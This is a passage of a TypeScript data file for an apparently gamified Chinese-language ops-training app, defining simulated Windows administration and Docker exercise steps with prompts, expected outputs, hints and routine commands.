    { id: "reg-env", title: "查看环境变量注册表", prompt: "系统级环境变量存在注册表键 HKLM\\SYSTEM\\CurrentControlSet\\Control\\Session Manager\\Environment 里。用 reg query 读出来，Path 就在其中。", check: "键值里 Path、TEMP、TMP、OS 都有，Path 的类型是 REG_EXPAND_SZ", hint: 'reg query "HKLM\\SYSTEM\\CurrentControlSet\\Control\\Session Manager\\Environment"', command: 'reg query "HKLM\\SYSTEM\\CurrentControlSet\\Control\\Session Manager\\Environment"', action: "win-reg" },
  ]},
  { id: 12, title: "系统文件检查", subtitle: "sfc 和 DISM 修复系统文件。", difficulty: 4, icon: "🔧", steps: [
    { id: "sfc", title: "扫描系统文件", prompt: "扫描一遍系统文件，看有没有被损坏的（教学模拟，不用真的等十分钟）。", check: "最后一行 Windows Resource Protection did not find any integrity violations.", hint: "sfc /scannow", command: "sfc /scannow", action: "win-sfc" },
    { id: "dism", title: "检查系统镜像", prompt: "检查系统镜像（组件存储）的健康状态。", check: "最后两行 The component store is repairable. / The operation completed successfully.", hint: "DISM /Online /Cleanup-Image /CheckHealth", command: "DISM /Online /Cleanup-Image /CheckHealth", action: "win-dism" },
  ]},
  { id: 13, title: "网络诊断进阶", subtitle: "tracert / nslookup / netsh。", difficulty: 4, icon: "🌐", steps: [
    { id: "tracert", title: "路由追踪", prompt: "追踪到 8.8.8.8 的每一跳，看数据包从哪里出去。", check: "四跳，最后一跳是 dns.google [8.8.8.8]，末尾 Trace complete.", hint: "tracert 8.8.8.8", command: "tracert 8.8.8.8", action: "win-tracert" },
    { id: "nslookup", title: "DNS 查询", prompt: "用 DNS 把域名解析成 IP 地址。", check: "Name 是 ops-lab.local，Address 是 192.168.1.100", hint: "nslookup ops-lab.local", command: "nslookup ops-lab.local", action: "win-nslookup" },
    { id: "ipconfig-all", title: "完整 IP 配置", prompt: "看每块网卡的完整配置，加 /all 连 MAC 和 DNS 都出来。", check: "Ethernet adapter Ethernet0 段落里有 Physical Address 和两个 DNS 地址", hint: "ipconfig /all", command: "ipconfig /all", action: "win-ipconfig" },
  ]},
  { id: 14, title: "防火墙管理", subtitle: "查看和管理 Windows 防火墙规则。", difficulty: 4, icon: "🛡", steps: [
    { id: "fw-list", title: "查看防火墙规则", prompt: "看防火墙规则（先看前 10 条）。", check: "表格有 Name / DisplayName / Enabled / Action 四列，Action 都是 Allow", hint: "Get-NetFirewallRule | Select-Object -First 10", command: "Get-NetFirewallRule | Select-Object -First 10", action: "win-firewall" },
    { id: "fw-block", title: "查看阻止规则", prompt: "只看阻止类规则：哪些流量被拦了。", check: "Action 列全是 Block，其中 BlockRDP-In-TCP 是 False（没启用）", hint: "Get-NetFirewallRule -Action Block", command: "Get-NetFirewallRule -Action Block", action: "win-firewall" },
  ]},
  { id: 15, title: "本地用户管理", subtitle: "Get-LocalUser / Get-LocalGroup。", difficulty: 3, icon: "👤", steps: [
    { id: "users", title: "查看本地用户", prompt: "看本机有哪些账号，哪个是启用的。", check: "四行账号，只有 Student 的 Enabled 是 True", hint: "Get-LocalUser", command: "Get-LocalUser", action: "win-users" },
    { id: "groups", title: "查看本地组", prompt: "看本机有哪些组，权限高低一目了然。", check: "四组：Administrators / Backup Operators / Remote Desktop Users / Users", hint: "Get-LocalGroup", command: "Get-LocalGroup", action: "win-groups" },
  ]},
  { id: 16, title: "磁盘管理", subtitle: "Get-Disk / Get-Partition。", difficulty: 3, icon: "💾", steps: [
    { id: "disk", title: "查看磁盘", prompt: "看物理磁盘的信息和健康状态。", check: "两块盘，HealthStatus 都是 Healthy，OperationalStatus 都是 Online", hint: "Get-Disk", command: "Get-Disk", action: "win-disk" },
    { id: "partition", title: "查看分区", prompt: "看磁盘上的分区和盘符对应关系。", check: "C 盘 IsBoot 是 True（系统分区），D 盘是 Basic", hint: "Get-Partition", command: "Get-Partition", action: "win-partition" },
  ]},

  // ── Phase 3: 高级 (17-24) ──
  { id: 17, title: "性能监控", subtitle: "Get-Counter 实时性能计数器。", difficulty: 4, icon: "📈", steps: [
    { id: "counter-cpu", title: "CPU 使用率", prompt: "读性能计数器 \\Processor(_Total)\\% Processor Time —— CPU 总占用率。", check: "CounterSamples 那行给出 processor(_total) 的百分比数值 12.48", hint: "Get-Counter '\\Processor(_Total)\\% Processor Time'", command: "Get-Counter '\\Processor(_Total)\\% Processor Time'", action: "win-counter" },
    { id: "counter-mem", title: "内存使用率", prompt: "读性能计数器 \\Memory\\Available MBytes —— 内存还剩多少 MB 可用。", check: "CounterSamples 那行给出 memory 可用量的值 8192", hint: "Get-Counter '\\Memory\\Available MBytes'", command: "Get-Counter '\\Memory\\Available MBytes'", action: "win-counter" },
  ]},
  { id: 18, title: "任务管理器", subtitle: "tasklist / taskkill 命令行版。", difficulty: 3, icon: "⚙", steps: [
    { id: "tasklist", title: "查看进程列表", prompt: "用命令行版的进程列表看所有进程和内存占用。", check: "五行进程，powershell.exe 和 chrome.exe 各带 Mem Usage", hint: "tasklist", command: "tasklist", action: "win-tasklist" },
    { id: "tasklist-svc", title: "查看服务进程", prompt: "加 /svc，顺便看每个进程承载了哪些服务。", check: "svchost.exe 那行 Services 列是 EventSystem, Schedule, W32Time", hint: "tasklist /svc", command: "tasklist /svc", action: "win-tasklist" },
  ]},
  { id: 19, title: "系统信息汇总", subtitle: "systeminfo 一条命令看全部。", difficulty: 2, icon: "📊", steps: [
    { id: "systeminfo", title: "完整系统信息", prompt: "一条命令看完整系统体检报告。", check: "含 OS Name / OS Version / Total Physical Memory / Hotfix(s) 2 Hotfix(s) Installed. / Network Card(s)", hint: "systeminfo", command: "systeminfo", action: "win-systeminfo" },
  ]},
  { id: 20, title: "服务高级操作", subtitle: "Restart-Service / 设置启动类型。", difficulty: 3, icon: "⚙", steps: [
    { id: "restart-svc", title: "重启服务", prompt: "重启 W32Time 服务（等于先停再起）。", check: "命令静默；Get-Service W32Time 显示 Running（重启后服务是活的）", hint: "Restart-Service W32Time", command: "Restart-Service W32Time", action: "win-restart" },
    { id: "stop-svc", title: "停止服务", prompt: "停止 W32Time 服务。", check: "命令静默；Get-Service W32Time 变成 Stopped", hint: "Stop-Service W32Time", command: "Stop-Service W32Time", action: "win-stop" },
    { id: "start-svc", title: "再次启动", prompt: "再把它启回来，让服务保持可用。", check: "命令静默；Get-Service W32Time 又变成 Running", hint: "Start-Service W32Time", command: "Start-Service W32Time", action: "win-start" },
  ]},
  { id: 21, title: "文件内容搜索", subtitle: "Select-String 在文件中搜索文本。", difficulty: 3, icon: "🔍", steps: [
    { id: "select-string", title: "搜索日志", prompt: "在 Logs 目录的所有 .log 文件里搜 Error，定位出事那一行。", check: "三行匹配结果，格式是 文件名:行号:内容", hint: "Select-String -Path Logs\\*.log -Pattern 'Error'", command: "Select-String -Path Logs\\*.log -Pattern 'Error'", action: "win-search" },
    { id: "select-count", title: "统计匹配数", prompt: "不要每行内容，只要一个数字：Error 一共出现几次。", check: "只回一个数字 3", hint: "(Select-String -Path Logs\\*.log -Pattern 'Error').Count", command: "(Select-String -Path Logs\\*.log -Pattern 'Error').Count", action: "win-search" },
  ]},
  { id: 22, title: "远程管理", subtitle: "Enter-PSSession / Invoke-Command。", difficulty: 4, icon: "🖥", steps: [
    { id: "remote", title: "远程连接（模拟）", prompt: "登录到远程主机 OPS-REMOTE 开一个会话（教学模拟）。", check: "提示符变成 [OPS-REMOTE]: PS C:\\Users\\Administrator\\Documents>", hint: "Enter-PSSession -ComputerName OPS-REMOTE", command: "Enter-PSSession -ComputerName OPS-REMOTE", action: "win-remote" },
  ]},
  { id: 23, title: "PowerShell 管道", subtitle: "Where-Object / Select-Object / Sort-Object。", difficulty: 4, icon: "⇉", steps: [
    { id: "where", title: "筛选进程", prompt: "把进程列表筛一遍：只看 CPU 占用超过 1 秒的。", check: "五行变四行，CPU 0.4 的 W32Time 被筛掉了", hint: "Get-Process | Where-Object {$_.CPU -gt 1}", command: "Get-Process | Where-Object {$_.CPU -gt 1}", action: "win-where" },
    { id: "select", title: "选择属性", prompt: "只要三列：Name / CPU / Id，其他属性都不要。", check: "表头只有 Name、CPU、Id 三列", hint: "Get-Process | Select-Object Name, CPU, Id", command: "Get-Process | Select-Object Name, CPU, Id", action: "win-select" },
    { id: "sort", title: "排序", prompt: "按 CPU 从高到低排序，找出最吃 CPU 的进程。", check: "第一行是 msedge（5.2），最后一行是 W32Time（0.4）", hint: "Get-Process | Sort-Object CPU -Descending", command: "Get-Process | Sort-Object CPU -Descending", action: "win-sort" },
  ]},
  { id: 24, title: "Windows 更新", subtitle: "Get-HotFix 检查补丁状态。", difficulty: 3, icon: "🔄", steps: [
    { id: "hotfix-list", title: "查看已安装补丁", prompt: "看已经装了哪些补丁。", check: "两行：KB5034441 和 KB5034231，带安装日期", hint: "Get-HotFix", command: "Get-HotFix", action: "win-hotfix" },
    { id: "hotfix-id", title: "检查特定补丁", prompt: "只查某一个补丁装没装（KB5034441）。", check: "只回 KB5034441 一行，说明它已经装上了", hint: "Get-HotFix -Id KB5034441", command: "Get-HotFix -Id KB5034441", action: "win-hotfix" },
  ]},

  // ── Phase 4: 专家 (25-29) ──
  { id: 25, title: "AD 概念", subtitle: "Get-ADUser / Get-ADComputer 模拟。", difficulty: 4, icon: "🏢", steps: [
    { id: "ad-user", title: "查看 AD 用户（模拟）", prompt: "从域控查 AD 里的用户对象（教学模拟）。", check: "三段对象信息：Administrator / opsadmin / Student，opsadmin 的 MemberOf 是 Domain Admins", hint: "Get-ADUser -Filter *", command: "Get-ADUser -Filter *", action: "win-ad" },
    { id: "ad-computer", title: "查看 AD 计算机", prompt: "查 AD 里加入域的计算机。", check: "两段对象：OPS-LAB 和 OPS-REMOTE，各带 DNSHostName 和 OperatingSystem", hint: "Get-ADComputer -Filter *", command: "Get-ADComputer -Filter *", action: "win-ad" },
  ]},
  { id: 26, title: "PowerShell 脚本", subtitle: "编写和执行 .ps1 脚本。", difficulty: 4, icon: "📝", steps: [
    { id: "script-create", title: "创建脚本", prompt: "先建一个脚本文件 check.ps1。", check: "终端打印出新建文件的表格，Name 是 check.ps1", hint: "New-Item check.ps1 -ItemType File", command: "New-Item check.ps1 -ItemType File", action: "win-new" },
    { id: "script-exec", title: "执行脚本（模拟）", prompt: "执行上一步建好的脚本：用 .\\check.ps1 运行当前目录下的它（教学模拟，不用真的写内容）。", check: "终端打印脚本的体检结果，最后一行是 Result: OK", hint: ".\\check.ps1", command: ".\\check.ps1", action: "win-script" },
  ]},
  { id: 27, title: "Windows 日志高级", subtitle: "导出和分析事件日志。", difficulty: 4, icon: "📋", steps: [
    { id: "export-log", title: "导出日志", prompt: "把 System 事件日志最新的 100 条用 Export-Csv 导出到当前目录的 logs.csv，方便用 Excel 分析。", check: "命令静默无输出＝导出成功（真机同样不打印）；当前目录生成 logs.csv", hint: "Get-EventLog -LogName System -Newest 100 | Export-Csv logs.csv", command: "Get-EventLog -LogName System -Newest 100 | Export-Csv logs.csv", action: "win-export" },
  ]},
  { id: 28, title: "网络配置高级", subtitle: "netsh 配置网络参数。", difficulty: 4, icon: "🌐", steps: [
    { id: "netsh-show", title: "查看网络配置", prompt: "用 netsh 读网卡的 IP / 网关 / DNS 配置。", check: "Configuration for interface Ethernet0 下面有 IP Address 192.168.1.100、Default Gateway 192.168.1.1，DNS servers 一行是 None", hint: "netsh interface ip show config", command: "netsh interface ip show config", action: "win-netsh" },
  ]},
  { id: 29, title: "系统恢复", subtitle: "检查点和系统还原。", difficulty: 4, icon: "🔄", steps: [
    { id: "checkpoint", title: "创建还原点（模拟）", prompt: "打补丁之前先留一条后路：创建一个描述为 Before Update 的系统还原点。", check: "终端没有任何输出＝成功（Checkpoint-Computer 真机也是静默的）", hint: "Checkpoint-Computer -Description 'Before Update'", command: "Checkpoint-Computer -Description 'Before Update'", action: "win-checkpoint" },
    { id: "restore-list", title: "确认还原点", prompt: "刚建的还原点看不见，把系统里的还原点列出来确认它真的在。", check: "表格里出现一行 Before Update，CreationTime 是 2026/9/10", hint: "Get-ComputerRestorePoint", command: "Get-ComputerRestorePoint", action: "win-restore" },
  ]},

  // ── Phase 5: 终极考核 (30) ──
  { id: 30, title: "终极 Windows 考核", subtitle: "🪟 服务器全面体检：服务、进程、磁盘、网络、日志、补丁！", difficulty: 5, icon: "🚒", steps: [
    { id: "boss-service", title: "🚨 检查所有服务状态", prompt: "第一步：列出所有服务，找出哪个停了。", check: "四行服务，wuauserv 是 Stopped", hint: "Get-Service", command: "Get-Service", action: "win-services" },
    { id: "boss-fix", title: "🚨 修复停止的服务", prompt: "第二步：把停掉的 wuauserv（Windows 更新服务）启起来。", check: "命令静默；再查 Get-Service wuauserv 变成 Running", hint: "Start-Service wuauserv", command: "Start-Service wuauserv", action: "win-start" },
    { id: "boss-disk", title: "🚨 检查磁盘空间", prompt: "第三步：看磁盘空间，判断够不够用。", check: "C 盘和 D 盘各一行，HealthStatus 都是 Valid，带 SizeRemaining 和 Size", hint: "Get-Volume", command: "Get-Volume", action: "win-volume" },
    { id: "boss-process", title: "🟡 检查高 CPU 进程", prompt: "第四步：按 CPU 从高到低排，只看最吃 CPU 的 5 个进程。", check: "五行进程按 CPU(s) 从 5.2 排到 0.4，第一行是 msedge", hint: "Get-Process | Sort-Object CPU -Descending | Select-Object -First 5", command: "Get-Process | Sort-Object CPU -Descending | Select-Object -First 5", action: "win-process" },
    { id: "boss-network", title: "🟡 检查网络连通性", prompt: "第五步：测本机网络连通性。", check: "四行回包，Source 是 OPS-LAB，IPV4Address 是 127.0.0.1", hint: "Test-Connection localhost", command: "Test-Connection localhost", action: "win-ping" },
    { id: "boss-port", title: "🟡 检查监听端口", prompt: "第六步：看监听端口，确认该开的服务都开着。", check: "四行 Listen 端口：80 / 443 / 3389 / 5985，带 OwningProcess", hint: "Get-NetTCPConnection -State Listen", command: "Get-NetTCPConnection -State Listen", action: "win-netstat" },
    { id: "boss-events", title: "🟢 检查系统日志", prompt: "第七步：看系统事件日志，找出那条 Error。", check: "三行事件，最后一行 EntryType 是 Error", hint: "Get-EventLog -LogName System -Newest 5", command: "Get-EventLog -LogName System -Newest 5", action: "win-eventlog" },
    { id: "boss-archive", title: "🟢 归档系统日志", prompt: "最后：把日志归档成 system-backup.zip 交差。", check: "命令静默（真机也不打印）；时间线提示日志已经归档成 system-backup.zip", hint: "Compress-Archive Logs system-backup.zip", command: "Compress-Archive Logs system-backup.zip", action: "win-archive" },
  ]},
];

// ─── Challenge Levels: Docker (30) ───────────────────────────

const dockerLevels: ChallengeLevel[] = [
  // ── Phase 1: 基础 (1-8) ──
  { id: 1, title: "镜像基础", subtitle: "从远程仓库拉取并检查本地镜像。", difficulty: 1, icon: "▣", steps: [
    { id: "version", title: "检查 Docker", prompt: "先确认这台机器上 Docker 装好了、版本是多少。", check: "终端回一行 Docker version 26.1.0", hint: "docker --version", command: "docker --version", action: "docker-version" },
    { id: "pull", title: "拉取 nginx", prompt: "把 nginx 镜像从远程仓库拉到本地，之后才能用它起容器。", check: "终端出现 nginx:latest Pull complete；docker images 里能看到 nginx", hint: "docker pull nginx", command: "docker pull nginx", action: "docker-pull" },
    { id: "images", title: "查看镜像", prompt: "看本地现在有哪些镜像（镜像是容器的模板）。", check: "表格列出 nginx，带 TAG 和 SIZE", hint: "docker images", command: "docker images", action: "docker-images" },
  ]},
  { id: 2, title: "容器启动", subtitle: "把镜像变成运行中的服务。", difficulty: 2, icon: "▤", steps: [
    { id: "run", title: "启动 Web 容器", prompt: "把 nginx 镜像跑成一个叫 web 的容器：后台运行，宿主机的 8080 端口转到容器 80。", check: "终端回一行容器 ID；docker ps 里 web 是 Up，PORTS 是 8080:80", hint: "docker run -d --name web -p 8080:80 nginx", command: "docker run -d --name web -p 8080:80 nginx", action: "docker-run" },
    { id: "ps", title: "确认运行状态", prompt: "确认容器真的在跑，并看清它的 ID、镜像、状态、端口映射。", check: "STATUS 是 Up 3 seconds，NAMES 是 web", hint: "docker ps", command: "docker ps", action: "docker-ps" },
    { id: "logs", title: "查看服务日志", prompt: "读 web 容器的日志，确认服务真的起来了。", check: "三行日志，最后一行是 server listening on port 80", hint: "docker logs web", command: "docker logs web", action: "docker-logs" },
  ]},
  { id: 3, title: "构建自己的镜像", subtitle: "理解 Dockerfile、构建上下文和镜像标签。", difficulty: 3, icon: "△", steps: [
    { id: "build", title: "构建 demo", prompt: "用当前目录当构建上下文，按 Dockerfile 构建出 demo:latest 镜像。", check: "终端出现 [+] Building …… 和 naming to docker.io/library/demo:latest", hint: "docker build -t demo .", command: "docker build -t demo .", action: "docker-build" },
    { id: "run-demo", title: "部署 demo", prompt: "把刚构建的 demo 镜像跑成 app 容器，映射 3000 端口。", check: "终端回一行容器 ID；docker ps 里 app 在运行", hint: "docker run -d --name app -p 3000:80 demo", command: "docker run -d --name app -p 3000:80 demo", action: "docker-run-demo" },
    { id: "verify", title: "验证构建", prompt: "再列一次镜像，确认本地多了自己构建的 demo。", check: "REPOSITORY 列出现 demo，TAG 是 latest", hint: "docker images", command: "docker images", action: "docker-images" },
  ]},
  { id: 4, title: "数据与网络", subtitle: "让容器拥有持久化数据和可发现的网络。", difficulty: 4, icon: "⌘", steps: [
    { id: "volume", title: "创建数据卷", prompt: "创建一个叫 appdata 的数据卷：容器删了，数据还在。", check: "终端回一个 appdata", hint: "docker volume create appdata", command: "docker volume create appdata", action: "docker-volume" },
    { id: "volume-ls", title: "列出数据卷", prompt: "确认数据卷建好了。", check: "VOLUME NAME 里出现 appdata，DRIVER 是 local", hint: "docker volume ls", command: "docker volume ls", action: "docker-volume-ls" },
    { id: "network", title: "查看网络", prompt: "看看 Docker 自带哪些网络（bridge / host / none）。", check: "三行：bridge、host、none —— host 的 DRIVER 是 host，none 的 DRIVER 是 null", hint: "docker network ls", command: "docker network ls", action: "docker-network" },
  ]},
  { id: 5, title: "环境变量与配置", subtitle: "向容器传递配置信息。", difficulty: 3, icon: "🔧", steps: [
    { id: "run-env", title: "传入环境变量", prompt: "起一个容器，把配置以环境变量的形式传进去（ENV=production）。", check: "终端回一行容器 ID", hint: "docker run -d -e ENV=production --name envtest nginx", command: "docker run -d -e ENV=production --name envtest nginx", action: "docker-run" },
    { id: "inspect", title: "检查容器配置", prompt: "用 inspect 把 envtest 的完整配置打印出来查一遍。", check: "JSON 里 Config.Env 有 ENV=production，State.Status 是 running", hint: "docker inspect envtest", command: "docker inspect envtest", action: "docker-inspect" },
    { id: "exec-env", title: "在容器内查看变量", prompt: "进到容器里执行 env，确认变量真的注进去了。", check: "输出里有一行 ENV=production，还有 HOSTNAME=envtest", hint: "docker exec envtest env", command: "docker exec envtest env", action: "docker-exec" },
  ]},
  { id: 6, title: "容器生命周期", subtitle: "掌握 stop、start、restart 和 rm 的区别。", difficulty: 3, icon: "◐", steps: [
    { id: "seed-web", title: "准备一个 web 容器", prompt: "本关要停止的容器得先存在：后台启动一个叫 web 的容器，映射 8080 端口。", check: "终端回一行容器 ID；docker ps 里 web 是 Up 状态", hint: "docker run -d --name web -p 8080:80 nginx", command: "docker run -d --name web -p 8080:80 nginx", action: "docker-run" },
    { id: "stop", title: "停止容器", prompt: "优雅地停掉 web 容器（先发 SIGTERM 再 SIGKILL，不会丢数据）。", check: "终端回一个 web；docker ps 里已经看不到它", hint: "docker stop web", command: "docker stop web", action: "docker-stop" },
    { id: "ps-a", title: "查看所有容器", prompt: "用 -a 才能看到停掉的容器，看它的 STATUS 变成了什么。", check: "web 的 STATUS 是 Exited (0) 5 seconds ago", hint: "docker ps -a", command: "docker ps -a", action: "docker-ps" },
    { id: "start", title: "重启容器", prompt: "把停掉的 web 重新启动起来。", check: "终端回一个 web；docker ps 里它又是 Up", hint: "docker start web", command: "docker start web", action: "docker-start" },
    { id: "rm", title: "删除容器", prompt: "这个容器不再需要了，清理掉它：先停掉 web，再删除（真机上运行中的容器不允许直接 rm）。", check: "终端回一个 web；docker ps -a 里已经找不到它", hint: "docker stop web → docker rm web", command: "docker rm web", action: "docker-rm" },
  ]},
  { id: 7, title: "容器互联", subtitle: "让多个容器通过网络互相通信。", difficulty: 4, icon: "⇄", steps: [
    { id: "net-create", title: "创建自定义网络", prompt: "创建一个自定义网络 appnet，让容器之间能按名字互相找到。", check: "终端回一个 appnet", hint: "docker network create appnet", command: "docker network create appnet", action: "docker-network-create" },
    { id: "run-net", title: "在网络中启动容器", prompt: "把容器 db 接到 appnet 网络上。", check: "终端回一行容器 ID；docker network inspect appnet 的 Containers 里出现 db", hint: "docker run -d --name db --network appnet nginx", command: "docker run -d --name db --network appnet nginx", action: "docker-run" },
    { id: "net-inspect", title: "检查网络", prompt: "看 appnet 里挂了哪些容器。", check: "JSON 的 Containers 字段里有 db", hint: "docker network inspect appnet", command: "docker network inspect appnet", action: "docker-network-inspect" },
  ]},
  { id: 8, title: "清理与维护", subtitle: "保持 Docker 环境整洁。", difficulty: 3, icon: "🧹", steps: [
    { id: "seed-demo-image", title: "准备一个 demo 镜像", prompt: "后面要删的 demo 镜像得先在本地：用当前目录构建一个 demo:latest。", check: "终端出现 naming to docker.io/library/demo:latest；docker images 里能看到 demo", hint: "docker build -t demo .", command: "docker build -t demo .", action: "docker-build" },
    { id: "system-df", title: "查看空间使用", prompt: "看 Docker 占了多少磁盘：镜像、容器、数据卷各占多少。", check: "三行 Images / Containers / Local Volumes，各带 SIZE", hint: "docker system df", command: "docker system df", action: "docker-system-df" },
    { id: "rmi", title: "删除镜像", prompt: "删掉不再用的 demo 镜像。", check: "终端出现 Untagged: demo:latest 和 Deleted: sha256……", hint: "docker rmi demo", command: "docker rmi demo", action: "docker-rmi" },
    { id: "prune", title: "清理停止的容器", prompt: "一键清理所有已经停止的容器。", check: "终端回一行 Total reclaimed space: 0B", hint: "docker container prune", command: "docker container prune", action: "docker-prune" },
  ]},

  // ── Phase 2: 进阶 (9-16) ──
  { id: 9, title: "交互式操作", subtitle: "docker exec -it 进入容器内部。", difficulty: 3, icon: "🖥", steps: [
    { id: "seed-web", title: "准备一个 web 容器", prompt: "exec 只能进正在运行的容器，所以先自己造一个：后台启动 web。", check: "终端回一行容器 ID；docker ps 里 web 是 Up", hint: "docker run -d --name web -p 8080:80 nginx", command: "docker run -d --name web -p 8080:80 nginx", action: "docker-run" },
    { id: "exec-sh", title: "进入容器 shell", prompt: "在 web 容器里开一个 shell（-it 表示交互式终端）。", check: "终端提示 attached to the shell inside container web", hint: "docker exec -it web sh", command: "docker exec -it web sh", action: "docker-exec" },
    { id: "exec-ls", title: "查看容器内文件", prompt: "不打开 shell，直接用 exec 看容器里 /etc/nginx 有哪些文件。", check: "列出 nginx.conf、conf.d、mime.types 等文件", hint: "docker exec web ls /etc/nginx", command: "docker exec web ls /etc/nginx", action: "docker-exec" },
  ]},
  { id: 10, title: "镜像标签与推送", subtitle: "docker tag 和 docker push。", difficulty: 3, icon: "🏷", steps: [
    { id: "seed-demo-image", title: "准备一个 demo 镜像", prompt: "要打标签的镜像得先在本地：用当前目录构建 demo:latest。", check: "终端出现 naming to docker.io/library/demo:latest", hint: "docker build -t demo .", command: "docker build -t demo .", action: "docker-build" },
    { id: "tag", title: "标记镜像", prompt: "给 demo 镜像打一个新标签 myregistry/demo:v1，准备推到仓库。", check: "命令静默无输出（真机 tag 不打印），docker images 里能看到新标签", hint: "docker tag demo myregistry/demo:v1", command: "docker tag demo myregistry/demo:v1", action: "docker-tag" },
    { id: "push", title: "推送镜像（模拟）", prompt: "上一步已经给镜像打好了 myregistry/demo:v1 标签。用 docker push 把它推到镜像仓库。", check: "终端出现 The push refers to repository 和 digest: sha256:……", hint: "docker push myregistry/demo:v1", command: "docker push myregistry/demo:v1", action: "docker-push" },
  ]},
  { id: 11, title: "容器资源限制", subtitle: "限制 CPU 和内存使用。", difficulty: 4, icon: "📊", steps: [
    { id: "run-limited", title: "限制资源启动", prompt: "起一个容器并限制它的资源：CPU 1 核、内存 256MB。", check: "终端回一行容器 ID；docker stats 里 limited 的 LIMIT 是 256MiB", hint: "docker run -d --name limited --cpus=1 --memory=256m nginx", command: "docker run -d --name limited --cpus=1 --memory=256m nginx", action: "docker-run" },
    { id: "stats", title: "查看资源使用", prompt: "看运行中容器的 CPU 和内存占用。", check: "表里有一行 limited，MEM USAGE / LIMIT 显示 5.2MiB / 256MiB", hint: "docker stats --no-stream", command: "docker stats --no-stream", action: "docker-stats" },
  ]},
  { id: 12, title: "容器进程查看", subtitle: "docker top 查看容器内进程。", difficulty: 2, icon: "⚙", steps: [
    { id: "seed-web", title: "准备一个 web 容器", prompt: "要看容器里的进程，得先有个在跑的容器：启动 web。", check: "终端回一行容器 ID；docker ps 能看到 web", hint: "docker run -d --name web -p 8080:80 nginx", command: "docker run -d --name web -p 8080:80 nginx", action: "docker-run" },
    { id: "top", title: "查看容器进程", prompt: "看 web 容器内部跑着哪些进程（PID 是容器里的编号，不是宿主机的）。", check: "两行：nginx master process 和 nginx worker process", hint: "docker top web", command: "docker top web", action: "docker-top" },
  ]},
  { id: 13, title: "Docker Compose 基础", subtitle: "docker-compose.yml 管理多容器。", difficulty: 4, icon: "📄", steps: [
    { id: "compose-up", title: "启动服务栈", prompt: "用 compose 按 docker-compose.yml 一次把整个服务栈起起来（-d 后台运行）。", check: "终端出现 Running 3/3，opslab-web-1 / opslab-db-1 / opslab-cache-1 都是 Started", hint: "docker compose up -d", command: "docker compose up -d", action: "docker-compose-up" },
    { id: "compose-ps", title: "查看服务状态", prompt: "看这个服务栈里每个服务的状态。", check: "三行容器，SERVICE 列是 web / db / cache，STATUS 是 Up 10 seconds", hint: "docker compose ps", command: "docker compose ps", action: "docker-compose-ps" },
    { id: "compose-down", title: "停止服务栈", prompt: "把整个服务栈停掉并删除（容器和网络一起清掉）。", check: "终端出现 Running 4/4，三个容器和 opslab_default 网络都是 Removed", hint: "docker compose down", command: "docker compose down", action: "docker-compose-down" },
  ]},
  { id: 14, title: "数据卷高级", subtitle: "bind mount vs named volume。", difficulty: 4, icon: "💾", steps: [
    { id: "run-bind", title: "绑定挂载", prompt: "用绑定挂载把宿主机的 /host/path 直接映射进容器的 /container/path（改宿主机文件，容器立刻能看到）。", check: "终端回一行容器 ID；想确认挂载怎么记的，docker inspect bindweb 的 Mounts 里 Type 是 bind", hint: "docker run -d --name bindweb -v /host/path:/container/path nginx", command: "docker run -d --name bindweb -v /host/path:/container/path nginx", action: "docker-run" },
    { id: "run-named", title: "命名卷挂载", prompt: "改用命名卷 mydata 挂到容器的 /data（数据交给 Docker 管理，比绑定挂载更安全）。", check: "终端回一行容器 ID；docker inspect volweb 的 Mounts 里 Type 是 volume，docker volume ls 里多出 mydata", hint: "docker run -d --name volweb -v mydata:/data nginx", command: "docker run -d --name volweb -v mydata:/data nginx", action: "docker-run" },
  ]},
  { id: 15, title: "容器文件复制", subtitle: "docker cp 在宿主机和容器间复制文件。", difficulty: 3, icon: "📋", steps: [
    { id: "seed-web", title: "准备一个 web 容器", prompt: "cp 要在宿主机和容器之间搬文件，先得有个容器：启动 web。", check: "终端回一行容器 ID，web 处于运行状态", hint: "docker run -d --name web -p 8080:80 nginx", command: "docker run -d --name web -p 8080:80 nginx", action: "docker-run" },
    { id: "cp-to", title: "复制到容器", prompt: "把宿主机当前目录的 config.yml 复制进 web 容器的 /etc/config.yml。", check: "命令静默无输出（真机 cp 成功时也不打印），说明复制成功", hint: "docker cp config.yml web:/etc/config.yml", command: "docker cp config.yml web:/etc/config.yml", action: "docker-cp" },
    { id: "cp-from", title: "从容器复制", prompt: "反过来：把 web 容器里的 /etc/nginx/nginx.conf 复制到宿主机当前目录 ./nginx.conf。", check: "命令静默（真机 cp 也一样）；时间线提示容器里的 nginx.conf 已经复制到当前目录", hint: "docker cp web:/etc/nginx/nginx.conf ./nginx.conf", command: "docker cp web:/etc/nginx/nginx.conf ./nginx.conf", action: "docker-cp" },
  ]},
  { id: 16, title: "镜像导入导出", subtitle: "docker save 和 docker load。", difficulty: 3, icon: "💿", steps: [
    { id: "seed-nginx-image", title: "准备一个 nginx 镜像", prompt: "要导出镜像，本地得先有它：从镜像仓库拉取 nginx。", check: "终端出现 Pull complete；docker images 里能看到 nginx", hint: "docker pull nginx", command: "docker pull nginx", action: "docker-pull" },
    { id: "save", title: "导出镜像", prompt: "把本地 nginx 镜像导出成 nginx.tar 文件，方便离线搬到别的机器。", check: "命令静默（真机 save 也不打印）；时间线提示镜像已经导出成 nginx.tar", hint: "docker save -o nginx.tar nginx", command: "docker save -o nginx.tar nginx", action: "docker-save" },
    { id: "load", title: "导入镜像", prompt: "在目标机器上用刚导出的 nginx.tar 把镜像导回来（这里还是同一个终端）。", check: "终端出现 Loaded image: nginx:latest", hint: "docker load -i nginx.tar", command: "docker load -i nginx.tar", action: "docker-load" },
  ]},

  // ── Phase 3: 高级 (17-24) ──
  { id: 17, title: "Dockerfile 最佳实践", subtitle: "多阶段构建、缓存优化。", difficulty: 4, icon: "📐", steps: [
    { id: "build-multi", title: "多阶段构建", prompt: "用多阶段 Dockerfile 构建优化过的 app:optimized 镜像。", check: "终端出现 naming to docker.io/library/app:optimized", hint: "docker build -t app:optimized .", command: "docker build -t app:optimized .", action: "docker-build" },
    { id: "images-size", title: "对比镜像大小", prompt: "对比一下优化前后的镜像大小。", check: "REPOSITORY 里 app 的 TAG 是 optimized，SIZE 比普通构建小", hint: "docker images", command: "docker images", action: "docker-images" },
  ]},
  { id: 18, title: "Docker 网络深入", subtitle: "bridge、overlay、macvlan 网络模式。", difficulty: 4, icon: "🌐", steps: [
    { id: "seed-web", title: "准备一个 web 容器", prompt: "最后一步要把容器接进网络，所以先得有个容器：启动 web。", check: "终端回一行容器 ID；docker ps 能看到 web", hint: "docker run -d --name web -p 8080:80 nginx", command: "docker run -d --name web -p 8080:80 nginx", action: "docker-run" },
